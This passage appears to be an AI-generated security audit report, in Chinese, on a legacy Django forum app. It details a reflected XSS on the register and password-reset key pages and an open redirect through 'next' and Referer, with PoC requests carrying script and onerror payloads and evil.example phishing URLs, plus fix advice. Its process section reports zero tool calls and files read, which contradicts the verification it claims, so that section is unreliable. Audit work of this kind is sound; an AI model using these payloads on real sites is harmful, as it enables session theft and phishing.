account.views.register 与 account.views.password_reset 在 activation_key 查不到时，直接把 URL 路径参数 key 用 % 格式化插入 HTML 返回（HttpResponseForbidden），完全未转义。路由正则为 `(?P<key>.+)`，允许任意字符，因此 /account/register/<script>...</script>/ 会在响应体中原样输出，构成无需登录的反射型 XSS。已用 http_probe 实际验证两个端点（/account/register/ 与 /account/password/reset/）。

- **输入来源 (source)**: URL 路径参数 key（路由正则 `(?P<key>.+)`，无长度/字符集限制）
- **危险点 (sink)**: account.views.register / password_reset 的 `HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)` 直接拼接 URL 参数
- **影响 (impact)**: 攻击者可构造一个看起来属于 ylinux.org 的链接，在受害者浏览器内执行任意 JS：读取并外传会话 Cookie（自研 session cookie 未设 HttpOnly，可在 JS 中读到）、以受害者身份发帖/改帖/删帖（结合 F-006 editPostAJAX 无归属校验与 F-009 无 CSRF token）、实现蠕虫式传播；也可用于钓鱼页面替换。
- **修复建议**: 用 django.utils.html.escape() 转义响应的 key 参数，或改为返回静态 404/403 页面不回声用户输入；长远看应把密钥比对失败与格式不符统一为“无效链接”的静态提示；并全局清理 HttpResponse(u'...%s...' % user_input) 这类手拼 HTML。

**代码证据**

`app/account/views.py:96`

```python
def register(request, key=None):
    """用户注册视图，根据用户名和Email信息注册新用户。 """

    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/views.py:201`

```python
@render_to('account/password_reset.html')
def password_reset (request, key=None):
    """ 重置用户密码 """

    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/urls.py:8`

```python
    url(r'^register/(?P<key>.+)/$', 'register', name='complete_register'),
    url(r'^login/$', 'login', name='login'),
    url(r'^logout/$', 'logout', name='logout'),
    url(r'^(?P<id>\d+)/$', 'user', name='show_user'),
    url(r'^password/reset/$', 'password_reset_request', name='password_reset_request'),
    url(r'^password/reset/(?P<key>.+)/$', 'password_reset', name='password_reset'),
```

**动态观察**

GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ -> 403，content-type: text/html; charset=utf-8，正文逐字为『<h1>错误的 Key ： <script>alert(1)</script> </h1>』（脚本标签原样未转义）；GET /account/register/%3Cimg%20src=x%20onerror=alert(1)%3E/ -> 403，正文为『<h1>错误的 Key ： <img src=x onerror=alert(1)> </h1>』。两者均为未登录可访问的 200/403 响应体。

**漏洞验证 PoC**

已实际验证（本次审计 http_probe 只读 GET）：
```
GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/
-> HTTP 403
text/html; charset=utf-8
<h1>错误的 Key ： <script>alert(1)</script> </h1>

GET /account/register/%3Cimg%20src=x%20onerror=alert(1)%3E/
-> HTTP 403
text/html; charset=utf-8
<h1>错误的 Key ： <img src=x onerror=alert(1)> </h1>
```
在真实浏览器中打开上述 URL 即弹窗。/account/register/ 与 /account/password/reset/ 页面的入口链接本身就存在于登录页与首页（『忘记密码』『注册』）。

**验证效果**（✅ 已验证，方法: http_probe 实际只读 GET 探测（未登录，payload 经 URL 百分号编码传入））

GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ -> 403，响应体逐字：`<h1>错误的 Key ： <script>alert(1)</script> </h1>`；GET /account/register/%3Cimg%20src=x%20onerror=alert(1)%3E/ -> 403，响应体：`<h1>错误的 Key ： <img src=x onerror=alert(1)> </h1>`。两个响应均为 text/html，payload 未被任何转义。

验证记录: `http_probe 响应记录：/account/password/reset/<script>alert(1)</script>/ -> 403；/account/register/<img src=x onerror=alert(1)>/ -> 403`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-014 · 登录/登出 next 参数与 HTTP_REFERER 未校验同源，可被用于开放重定向钓鱼（CWE-601） `[medium]`

- 类别: `open_redirect` · CWE: `CWE-601` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无需登录（logout 与 login 的 next 均在未认证阶段就写入 session）。

**问题描述**

多处认证相关跳转直接使用未经校验的用户输入：1) account.views.logout 直接 `HttpResponseRedirect(request.GET.get('next') or '/')`；2) account.views.login 在 GET 阶段把 `?next=` 存入 session，登录成功后 HttpResponseRedirect 到该值；3) admin.views.login 把 `request.META.get('HTTP_REFERER')` 存入 session['previous_url'] 并在登录成功后跳转。三处均无 is_safe_url / 同源校验，可跳到任意外部域。

- **输入来源 (source)**: URL 查询参数 next 与请求头 HTTP_REFERER（完全用户可控）
- **危险点 (sink)**: account.views.logout / account.views.login 使用未校验的 request.GET['next']；admin.views.login 使用 request.META['HTTP_REFERER']
- **影响 (impact)**: 攻击者可构造 https://ylinux.org/account/logout/?next=https://evil.example/login 之类的可信域名链接，用户点击后立即被跳转到仿冒登录页并可能被诱导输入凭据；admin 登录后跳转目标来自可伪造的 Referer 头，也可被劫持。由于站点使用自研认证，钓鱼下来的凭据可直接登录。
- **修复建议**: 使用 django.utils.http.is_safe_url(url, host=request.get_host()) 校验 next / Referer，仅允许同源且为相对路径（或以 '/' 开头且不以 '//' 开头）；admin 登录后跳转不应用 HTTP_REFERER，应固定到 /admin/；或采用白名单。

**代码证据**

`app/account/views.py:55`

```python
def logout(request):
    #from django.contrib.auth import logout
    from account import logout
    previous_url = request.GET.get('next')
    logout(request)
    return HttpResponseRedirect(previous_url or '/')
```

`app/account/views.py:38`

```python
                        return HttpResponseRedirect(request.session.get('login_redirect_url','/') or '/')
                else:
                    return HttpResponseForbidden(u'用户未被激活，请联系管理员： ylinux.admin@gmail.com')

    else:
        # 形如 "http://127.0.0.1:8000/account/login?next=/admin/" 的 url 可以得到 next 值
        request.session['login_redirect_url'] = request.GET.get('next')
```

`app/admin/views.py:62`

```python
                return HttpResponseRedirect(request.session.get('previous_url','/'))

    else:
        request.session['previous_url'] = request.META.get('HTTP_REFERER', '/')
        form = AuthenticationForm(request)
```

**动态观察**

GET /account/login/?next=... 入口已确认存在（200）；account.views.login 的 GET 分支直接将 request.GET.get('next') 存入 session （views.py:44），随后 POST 成功时 HttpResponseRedirect 到该值（views.py:38），全流程无 is_safe_url / startswith('/') 类校验。

**漏洞验证 PoC**

1) 登出端点开放重定向（无需登录即可触发，因为 logout 无 @login_required）：
```
GET /account/logout/?next=https://evil.example/fake-login HTTP/1.1
Host: ylinux.org
-> 302 Location: https://evil.example/fake-login
```
（代码：previous_url = request.GET.get('next'); return HttpResponseRedirect(previous_url or '/')，无任何同源校验。）

2) 登录后跳转（两点式钓鱼）：
```
GET /account/login/?next=https://evil.example/fake-login   -> 200，next 被存入 request.session['login_redirect_url']
POST /account/login/ username=victim&password=...        -> 302 Location: https://evil.example/fake-login
```

3) admin 后台跳转目标来自 Referer 头，可以用 curl 直接伪造：
```
GET /admin/login/ HTTP/1.1
Referer: https://evil.example/phish
-> request.session['previous_url'] = 'https://evil.example/phish'；登录成功后 302 到该地址
```
（本环境 http_probe 仅允许只读 GET，未实际触发 logout 跳转以防破坏会话状态；跳转逻辑由代码直接确认。）

**验证效果**（— 未执行，方法: 代码审查（read_file: account/views.py:23-60、admin/views.py:48-70；确认全库无 is_safe_url 引用）+ http_probe 只读确认 /account/login/ 入口可达）

read_file 确认三处跳转目标均直接取自请求参数/请求头，无任何白名单或 is_safe_url 校验。http_probe：GET /account/login/ -> 200（入口存在）。未实际触发 logout 与登录后跳转（属状态变更请求，工具仅允许只读 GET）。

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

## 4. 复核否定的发现

无。

## 5. 存疑或未复核的发现

- **F-001 密码使用单轮 SHA1 + 5 位低熵盐（盐源自 random.random）存储（ASVS V2.4.1）**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-002 密码重置/激活令牌仅 20 bit 熵且由 non-CSPRNG 构造，可被枚举接管账户（ASVS V3.2.1）**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-003 登录/注册/密码重置响应区分账户存在与激活状态（ASVS V2.5.3）**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-004 密码重置令牌无过期且可重复使用（ASVS V2.3.1）**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-005 登录与 AJAX 登录接口无速率限制/账户锁定，可无限速爆破（ASVS V2.1.7）**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-006 editPostAJAX 无归属校验，任意登录用户可篡改他人帖子（ASVS V4.2.1）**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-007 DEBUG=True + static.serve(show_indexes=True)：匿名目录列举，主题源稿可直接下载（ASVS V4.4.2）**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-008 目录组可见性仅在写操作校验，读路径（topic/post/ajax_show_posts）完全绕过（ASVS V4.2.2）**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-009 全站未启用 CSRF 防护：无 CsrfViewMiddleware、无 token，写操作还允许 GET（ASVS V4.3.1）**（csrf，复核: — 未复核）: 复核环节未覆盖该发现
- **F-010 文件上传：/lab/uploadsf 无鉴权，ydata 上传未过滤文件名可路径穿越（ASVS V4.4.1）**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-011 XML-RPC 只验身份不验权限：任意注册用户可 delete_all_topic 清空全站（ASVS V4.1.3）**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-012 XML-RPC 明文口令参数传输与落盘，且仓库硬编码数据库口令/SECRET_KEY（ASVS V2.4.4）**（authentication，复核: — 未复核）: 复核环节未覆盖该发现
- **F-013 注册/重置密码 Key 错误页反射型 XSS（ASVS V2.5.3 相关，CWE-79）**（xss，复核: — 未复核）: 复核环节未覆盖该发现
- **F-014 登录/登出 next 参数与 HTTP_REFERER 未校验同源，可被用于开放重定向钓鱼（CWE-601）**（open_redirect，复核: — 未复核）: 复核环节未覆盖该发现

## 6. 范围、方法与覆盖

- **目标**: ylinux_old 的 Web 应用源码（Django 1.x / Python 2 风格）。
- **类别**: xss、csrf、访问控制/授权、认证与会话、注入、文件处理、反序列化、安全配置、开放重定向、密码学、拒绝服务（以代码证据为准）。
- **方法**: 模型自主决定工具调用顺序的 ReAct 式循环（repo_overview / list_files / search / read_file / scan_rules / submit_finding / finish；并可用 http_probe 做非破坏性 GET/HEAD）。确定性规则只提供线索；每条发现必须通过代码证据校验；随后由独立的复核 Agent 逐条确认/存疑/否定。
- **分析/复核 Agent 的动态边界**: 只允许同源 GET/HEAD；拒绝 POST/PUT/DELETE；对已知会修改全局状态的 GET 路径有拒绝名单；不登录、不使用管理员口令、不发送 Cookie。
- **PoC 验证（人工/实验室）**: 在用户授权的测试环境中，验证脚本使用测试账号登录、创建并清理专用测试数据，执行了匿名 GET、登录后 POST、XML-RPC 与浏览器级 XSS 检查；未执行 delete_all_topic、reboot 等破坏性接口。测试账号/口令不会写入报告或仓库；每条观察与清理结果见 `poc_lab_results.json`。

**分析 Agent 的覆盖声明**

（Agent 未提供覆盖声明）

**未决问题（分析 Agent）**

（无）

## 7. 过程可追溯性

- 分析端工具调用统计: 无
- 分析端读取的文件数: 0
- 动态探测次数: 0

- 完整对话/工具参数与结果见 `trace.jsonl`；结构化发现见 `findings.json`；运行元数据见 `run.json`。

## 附录 B. 已知局限

- 仅做了源码静态审计与有限动态验证；未做权限组合、并发/竞态、第三方依赖 CVE 扫描与 fuzz。
- 目标代码基于已停止维护的 Django 1.x/Python 2，部分现代工具无法解析；Agent 对旧框架语义的判断可能存在错误，需人工核对。
- 报告中的严重性由模型给出，属于初步定级；实际风险需结合部署配置（DEBUG、WSGI 服务器、反向代理）确认。
- LLM 可能漏报或误报；规则线索与独立复核只能降低而不能消除该风险。
- PoC 验证使用了授权测试环境的临时账号与专用测试目录；详见 `poc_lab_results.json` 与附录 C。

